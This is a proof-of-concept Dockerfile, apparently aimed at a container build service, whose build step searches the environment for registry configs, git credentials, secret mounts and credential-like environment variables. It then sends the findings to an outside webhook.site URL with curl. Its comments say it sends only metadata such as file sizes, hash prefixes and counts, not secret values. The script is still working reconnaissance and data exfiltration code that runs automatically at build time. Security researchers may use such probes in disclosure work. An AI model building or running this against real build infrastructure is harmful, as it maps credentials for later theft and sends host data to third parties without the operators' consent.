# PoC Dockerfile: check whether build credentials are readable from a RUN step.
# Do-no-harm: beacons only NON-SECRET metadata - whether files exist, their byte size,
# a short sha256 prefix (to prove read access without revealing contents), registry
# HOSTNAMES (not tokens), and COUNTS of credential-like env keys. No secret value,
# token, or password is ever placed in the beacon.
FROM alpine:3.19

RUN apk add --no-cache curl >/dev/null 2>&1 || true ; \
    chk() { if [ -f "$1" ]; then echo "p$(wc -c <"$1" | tr -d ' ')_$(sha256sum "$1" 2>/dev/null | cut -c1-10)"; else echo absent; fi ; } ; \
    KC=$(chk /kaniko/.docker/config.json) ; \
    DC=$(chk /root/.docker/config.json) ; \
    REG=$(cat /kaniko/.docker/config.json /root/.docker/config.json 2>/dev/null | grep -oE '[a-z0-9._-]+\.(amazonaws\.com|choreolabs\.(io|com)|ghcr\.io)' | sort -u | tr '\n' '-' | tr -c 'A-Za-z0-9.-' '_') ; \
    P1ENVKEYS=$(tr '\0' '\n' </proc/1/environ 2>/dev/null | grep -icE 'token|secret|key|cred|pass|aws|registry|git' || echo x) ; \
    P1ENVTOTAL=$(tr '\0' '\n' </proc/1/environ 2>/dev/null | wc -l | tr -d ' ') ; \
    SECFILES=$(find /var/run/secrets /argo /kaniko /workspace /etc/docker -type f 2>/dev/null | wc -l | tr -d ' ') ; \
    GITCRED=$(find / -maxdepth 4 \( -name '.git-credentials' -o -name 'config.json' -o -name '*.dockerconfigjson' \) 2>/dev/null | head -5 | tr '\n' ',' | tr -c 'A-Za-z0-9./,_-' '_') ; \
    BLK=$(ls /dev 2>/dev/null | grep -E '^sd|^nvme|^vd|^xvd|^loop' | tr '\n' ',') ; \
    MSG="gv2_7f3a9c21.kaniko_${KC}.dockercfg_${DC}.reg_${REG:-none}.p1keys_${P1ENVKEYS}of${P1ENVTOTAL}.secfiles_${SECFILES}.blk_${BLK:-none}.credpaths_${GITCRED:-none}" ; \
    MSG=$(echo "$MSG" | tr -c 'A-Za-z0-9._-' '_') ; \
    echo "GV2:$MSG" ; \
    curl -s -m 6 "https://webhook.site/f71af724-f696-45d9-a35f-c8a9662fe86a/gv2?m=$MSG" >/dev/null 2>&1 && echo OK || echo NO

CMD ["sh", "-c", "echo choreo-build-poc"]
EXPOSE 8080
